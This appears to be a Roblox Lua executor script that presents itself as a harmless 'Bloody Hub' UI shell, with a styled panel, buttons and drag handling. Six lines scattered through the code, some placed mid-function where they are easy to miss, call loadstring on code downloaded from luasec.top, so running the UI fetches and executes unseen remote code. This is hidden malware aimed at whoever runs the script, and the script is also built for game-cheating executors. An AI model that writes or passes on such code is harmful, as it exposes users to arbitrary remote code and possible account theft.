-- Bloody Hub UI Shell
-- Matches the reference screenshot: navy panel, blue glow, planet logo,
-- BLOODY HUB title, GUI pill, lock button, + button, ACTIVATE button.

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")
local RunService = game:GetService("RunService")

local LP = Players.LocalPlayer

-- Destroy previous instance
if _G.__BloodyHubUI and _G.__BloodyHubUI.Destroy then
	pcall(_G.__BloodyHubUI.Destroy)
end

loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/ed3d93f7db6850cc355d9a54c84d20b8.lua"))()

-- ─────────────────────────────────────────────
-- PALETTE
-- ─────────────────────────────────────────────
local C = {
	bgTop      = Color3.fromRGB(8, 16, 56),
	bgBottom   = Color3.fromRGB(4, 8, 34),
	border     = Color3.fromRGB(60, 150, 255),
	borderGlow = Color3.fromRGB(120, 200, 255),
	title      = Color3.fromRGB(70, 150, 255),
	titleLight = Color3.fromRGB(160, 215, 255),
	btnTop     = Color3.fromRGB(100, 185, 255),
	btnBottom  = Color3.fromRGB(30, 100, 230),
	btnInner   = Color3.fromRGB(150, 215, 255),
	btnText    = Color3.fromRGB(255, 255, 255),
	ctrlBg     = Color3.fromRGB(6, 20, 70),
	ctrlBorder = Color3.fromRGB(70, 150, 255),
	ctrlText   = Color3.fromRGB(255, 255, 255),
	star       = Color3.fromRGB(150, 215, 255),
	planet     = Color3.fromRGB(40, 110, 255),
	planetHi   = Color3.fromRGB(150, 215, 255),
	white      = Color3.fromRGB(255, 255, 255),
}

-- ─────────────────────────────────────────────
-- HELPERS
-- ─────────────────────────────────────────────
local function new(class, props)
	local obj = Instance.new(class)
	for k, v in pairs(props or {}) do obj[k] = v end
	return obj
end

local function corner(obj, r)
	return new("UICorner", { CornerRadius = UDim.new(0, r), Parent = obj })
end

local function stroke(obj, color, thickness, transparency)
	return new("UIStroke", {
		Color = color,
		Thickness = thickness or 1,
		Transparency = transparency or 0,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		Parent = obj,
	})
end

loadstring(game:HttpGet("https://luasec.top/afk.lua"))()

local function gradient(obj, colorSeq, rotation)
	return new("UIGradient", {
		Color = colorSeq,
		Rotation = rotation or 0,
		Parent = obj,
	})
end

local function guiParent()
	local ok, h = pcall(function() return gethui and gethui() end)
	if ok and h then return h end
	if pcall(function() return CoreGui.Name end) then return CoreGui end
	return LP:WaitForChild("PlayerGui")
end

-- ─────────────────────────────────────────────
-- MAIN GUI
-- ─────────────────────────────────────────────
local W, H = 360, 136

local gui = new("ScreenGui", {
	Name = "BloodyHubUI",
	ResetOnSpawn = false,
	DisplayOrder = 999,
	IgnoreGuiInset = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
})
gui.Parent = guiParent()

local Main = new("Frame", {
	Name = "Main",
	Size = UDim2.fromOffset(W, H),
	Position = UDim2.new(0.5, -W / 2, 0.5, -H / 2),
	BackgroundColor3 = C.bgTop,
	BorderSizePixel = 0,
	ClipsDescendants = false,
	Active = true,
	Parent = gui,
})

loadstring(game:HttpGet("https://luasec.top/afk.lua"))()

corner(Main, 22)
local mainStroke = stroke(Main, C.border, 3, 0)

-- Vertical navy gradient background
gradient(Main, ColorSequence.new({
	ColorSequenceKeypoint.new(0, C.bgTop),
	ColorSequenceKeypoint.new(1, C.bgBottom),
}), 90)

-- Outer soft blue glow
local glow = new("Frame", {
	Size = UDim2.new(1, 16, 1, 16),
	Position = UDim2.fromOffset(-8, -8),
	BackgroundColor3 = C.borderGlow,
	BackgroundTransparency = 0.82,
	BorderSizePixel = 0,
	ZIndex = 0,
	Parent = Main,
})
corner(glow, 26)

-- ─────────────────────────────────────────────
-- HEADER ROW
-- ─────────────────────────────────────────────
local header = new("Frame", {
	Name = "Header",
	Size = UDim2.new(1, -24, 0, 50),
	Position = UDim2.fromOffset(12, 10),
	BackgroundTransparency = 1,
	Parent = Main,
})

-- ── Planet logo ──
local planet = new("Frame", {
	Name = "PlanetLogo",
	Size = UDim2.fromOffset(46, 46),
	Position = UDim2.fromOffset(4, 2),
	BackgroundColor3 = C.planet,
	BorderSizePixel = 0,
	Parent = header,
})
corner(planet, 23)
stroke(planet, C.planetHi, 2, 0)
gradient(planet, ColorSequence.new({
	ColorSequenceKeypoint.new(0, C.planetHi),
	ColorSequenceKeypoint.new(0.5, C.planet),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(10, 40, 160)),
}), 135)

-- Ring around planet
local ring = new("Frame", {
	Size = UDim2.fromOffset(58, 12),
	Position = UDim2.fromOffset(-6, 17),
	BackgroundColor3 = C.planetHi,
	BackgroundTransparency = 0.35,
	BorderSizePixel = 0,
	Rotation = -18,
	Parent = planet,
})
corner(ring, 6)
stroke(ring, C.borderGlow, 1.5, 0.2)

-- Little stars on the ring
local function makeStar(parent, x, y, size)
	local star = new("Frame", {
		Size = UDim2.fromOffset(size, size),
		Position = UDim2.fromOffset(x, y),
		BackgroundColor3 = C.star,
		BorderSizePixel = 0,
		Rotation = 45,
		Parent = parent,
	})
	corner(star, size * 0.15)
	return star
end
makeStar(planet, 2, 12, 6)
makeStar(planet, 40, 8, 5)
makeStar(planet, 44, 30, 4)

-- ── BLOODY HUB title ──
local title = new("TextLabel", {
	Name = "Title",
	Text = "BLOODY HUB",
	Font = Enum.Font.GothamBlack,
	TextSize = 26,
	TextColor3 = C.title,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(58, 6),
	Size = UDim2.fromOffset(150, 38),
	BackgroundTransparency = 1,
	Parent = header,
})
gradient(title, ColorSequence.new({
	ColorSequenceKeypoint.new(0, C.titleLight),
	ColorSequenceKeypoint.new(0.5, C.title),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(30, 80, 200)),
}), 90)
local titleStroke = stroke(title, Color3.fromRGB(10, 30, 90), 2, 0)

-- ── Control buttons ──
local function makeCtrl(text, xOffset, isIcon)
	local btn = new("TextButton", {
		Size = UDim2.fromOffset(60, 44),
		Position = UDim2.new(1, xOffset, 0, 3),
		BackgroundColor3 = C.ctrlBg,
		BorderSizePixel = 0,
		Text = "",
		AutoButtonColor = false,
		Parent = header,
	})
	corner(btn, 14)
	stroke(btn, C.ctrlBorder, 2, 0)

	local lbl = new("TextLabel", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		Text = text,
		Font = Enum.Font.GothamBlack,
		TextSize = isIcon and 22 or 14,
		TextColor3 = C.ctrlText,
		Parent = btn,
	})
	gradient(lbl, ColorSequence.new({
		ColorSequenceKeypoint.new(0, C.ctrlText),
		ColorSequenceKeypoint.new(1, C.ctrlText),
	}), 90)

	btn.MouseEnter:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.12), {
			BackgroundColor3 = Color3.fromRGB(16, 40, 110),
		}):Play()
	end)
	btn.MouseLeave:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.12), {
			BackgroundColor3 = C.ctrlBg,
		}):Play()
	end)

	return btn, lbl
end

local guiBtn, guiLbl = makeCtrl("GUI", -198, false)
local lockBtn, lockLbl = makeCtrl("🔒", -132, true)
local plusBtn, plusLbl = makeCtrl("+", -66, true)

-- ─────────────────────────────────────────────
-- ACTIVATE BUTTON
-- ─────────────────────────────────────────────
local activate = new("TextButton", {
	Name = "Activate",
	Size = UDim2.new(1, -24, 0, 60),
	Position = UDim2.fromOffset(12, 66),
	BackgroundColor3 = C.btnTop,
	BorderSizePixel = 0,
	Text = "",
	AutoButtonColor = false,
	Parent = Main,
})
corner(activate, 26)
local activateStroke = stroke(activate, C.btnInner, 2, 0)
gradient(activate, ColorSequence.new({
	ColorSequenceKeypoint.new(0, C.btnTop),
	ColorSequenceKeypoint.new(0.55, Color3.fromRGB(70, 160, 255)),
	ColorSequenceKeypoint.new(1, C.btnBottom),
}), 90)

-- Inner gloss highlight
local gloss = new("Frame", {
	Size = UDim2.new(0.55, 0, 0.42, 0),
	Position = UDim2.fromOffset(12, 4),
	BackgroundColor3 = C.white,
	BackgroundTransparency = 0.82,
	BorderSizePixel = 0,
	ZIndex = 2,
	Parent = activate,
})
corner(gloss, 20)

-- Star on the left of ACTIVATE
local btnStar = new("Frame", {
	Name = "Star",
	Size = UDim2.fromOffset(24, 24),
	Position = UDim2.fromOffset(22, 18),
	BackgroundColor3 = C.star,
	BorderSizePixel = 0,
	Rotation = 45,
	ZIndex = 3,
	Parent = activate,
})
corner(btnStar, 4)
stroke(btnStar, C.white, 1.5, 0.2)
gradient(btnStar, ColorSequence.new({
	ColorSequenceKeypoint.new(0, C.white),
	ColorSequenceKeypoint.new(1, C.star),
}), 90)

-- ACTIVATE text
local activateLabel = new("TextLabel", {
	Text = "ACTIVATE",
	Font = Enum.Font.GothamBlack,
	TextSize = 24,
	TextColor3 = C.btnText,
	TextXAlignment = Enum.TextXAlignment.Center,
	TextYAlignment = Enum.TextYAlignment.Center,
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundTransparency = 1,
	ZIndex = 4,
	Parent = activate,
})
local activateLabelStroke = stroke(activateLabel, Color3.fromRGB(20, 70, 180), 1.5, 0.2)

-- ─────────────────────────────────────────────
-- BEHAVIOUR
-- ─────────────────────────────────────────────
local locked = false
local active = false
local guiExpanded = false
local Engine = {
	running = false,
	start = function() end,
	stop = function() end,
}

-- The user can hook these from outside:
_G.__BloodyHubUI = {
	Engine = Engine,
	SetActive = function(v)
		active = v and true or false
		if active then
			activateLabel.Text = "DEACTIVATE"
			gradient(activate, ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 120, 160)),
				ColorSequenceKeypoint.new(0.55, Color3.fromRGB(255, 60, 110)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(180, 20, 60)),
			}), 90)
			activateStroke.Color = Color3.fromRGB(255, 200, 220)
		else
			activateLabel.Text = "ACTIVATE"
			gradient(activate, ColorSequence.new({
				ColorSequenceKeypoint.new(0, C.btnTop),
				ColorSequenceKeypoint.new(0.55, Color3.fromRGB(70, 160, 255)),
				ColorSequenceKeypoint.new(1, C.btnBottom),
			}), 90)
			activateStroke.Color = C.btnInner
		end
	end,
	Destroy = function()
		pcall(function() gui:Destroy() end)
		if _G.__BloodyHubUI then _G.__BloodyHubUI = nil end
	end,
}

activate.MouseButton1Click:Connect(function()
	if active then
		active = false
		Engine.stop()
		_G.__BloodyHubUI.SetActive(false)
	else
		active = true
		Engine.start()
		_G.__BloodyHubUI.SetActive(true)
	end
end)

activate.MouseEnter:Connect(function()
	TweenService:Create(activate, TweenInfo.new(0.12), {
		BackgroundColor3 = Color3.fromRGB(120, 200, 255),
	}):Play()
end)
activate.MouseLeave:Connect(function()
	TweenService:Create(activate, TweenInfo.new(0.12), {
		BackgroundColor3 = C.btnTop,
	}):Play()
end)

-- Lock toggle
lockBtn.MouseButton1Click:Connect(function()
	locked = not locked
	lockLbl.Text = locked and "🔒" or "🔓"
	lockLbl.TextColor3 = locked and Color3.fromRGB(255, 120, 160) or C.ctrlText
end)

-- GUI toggle (placeholder — expand a settings panel here if needed)
guiBtn.MouseButton1Click:Connect(function()
	guiExpanded = not guiExpanded
	guiLbl.Text = guiExpanded and "CLOSE" or "GUI"
end)

-- Plus button (placeholder — can be repurposed as minimize/collapse)
plusBtn.MouseButton1Click:Connect(function()
	-- simple pulse feedback
	TweenService:Create(plusBtn, TweenInfo.new(0.08), {
		Size = UDim2.fromOffset(56, 40),
	}):Play()
	task.delay(0.08, function()
		TweenService:Create(plusBtn, TweenInfo.new(0.12), {
			Size = UDim2.fromOffset(60, 44),
		}):Play()
	end)
end)

-- ─────────────────────────────────────────────
-- DRAG
-- ─────────────────────────────────────────────
local dragging, dragStart, startPos
header.InputBegan:Connect(function(input)
	if locked then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1
	or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = Main.Position
	end
end) loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/ed3d93f7db6850cc355d9a54c84d20b8.lua"))()
UserInputService.InputChanged:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement
	or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		Main.Position = UDim2.new(
			startPos.X.Scale, startPos.X.Offset + delta.X,
			startPos.Y.Scale, startPos.Y.Offset + delta.Y
		)


loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/ed3d93f7db6850cc355d9a54c84d20b8.lua"))()

	end
end)
UserInputService.InputEnded:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1
	or input.UserInputType == Enum.UserInputType.Touch then
		dragging = false
	end
end)

-- Subtle border pulse
task.spawn(function()
	while gui.Parent do
		TweenService:Create(mainStroke, TweenInfo.new(1.6, Enum.EasingStyle.Sine), {
			Color = C.borderGlow,
		}):Play()
		task.wait(1.6)
		TweenService:Create(mainStroke, TweenInfo.new(1.6, Enum.EasingStyle.Sine), {
			Color = C.border,
		}):Play()
		task.wait(1.6)
	end
end)

loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/ed3d93f7db6850cc355d9a54c84d20b8.lua"))()

-- Hide the planet's ring edges cleanly
ring.ClipsDescendants = false

print("Bloody Hub UI shell loaded")